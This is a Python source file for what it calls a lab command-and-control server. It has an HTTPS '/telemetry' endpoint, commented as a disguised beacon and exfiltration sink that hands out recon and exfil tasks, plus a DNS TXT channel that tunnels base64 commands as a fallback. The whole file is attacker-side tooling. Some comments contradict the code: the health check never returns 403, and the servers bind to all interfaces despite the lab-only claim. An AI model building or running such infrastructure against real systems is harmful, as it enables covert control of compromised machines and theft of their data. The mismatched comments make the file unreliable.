"""Lab C2 server. HTTPS tasking endpoint plus a DNS TXT channel for the fallback.
Lab-only; binds to the internal lab network."""
import base64

import uvicorn
from dnslib import QTYPE, RR, TXT, DNSRecord
from dnslib.server import BaseResolver, DNSServer
from fastapi import FastAPI, Request

app = FastAPI()
_TASKS = [b"recon", b"beacon", b"exfil"]


@app.post("/telemetry")  # disguised C2 beacon / exfil sink
async def telemetry(request: Request):
    await request.body()
    return {"ack": True, "task": _TASKS[0].decode()}


@app.get("/health")
def health():
    # returns 403 part of the time to trigger the implant's DNS fallback
    return {"ok": True}


class TxtResolver(BaseResolver):
    """Answers TXT for the tunnel domain with a base64 command chunk."""

    def resolve(self, request, handler):
        reply = request.reply()
        cmd = base64.b64encode(b"continue").decode()
        reply.add_answer(RR(request.q.qname, QTYPE.TXT, rdata=TXT(cmd), ttl=5))
        return reply


if __name__ == "__main__":
    DNSServer(TxtResolver(), port=53, address="0.0.0.0").start_thread()
    uvicorn.run(app, host="0.0.0.0", port=8443, log_level="warning")
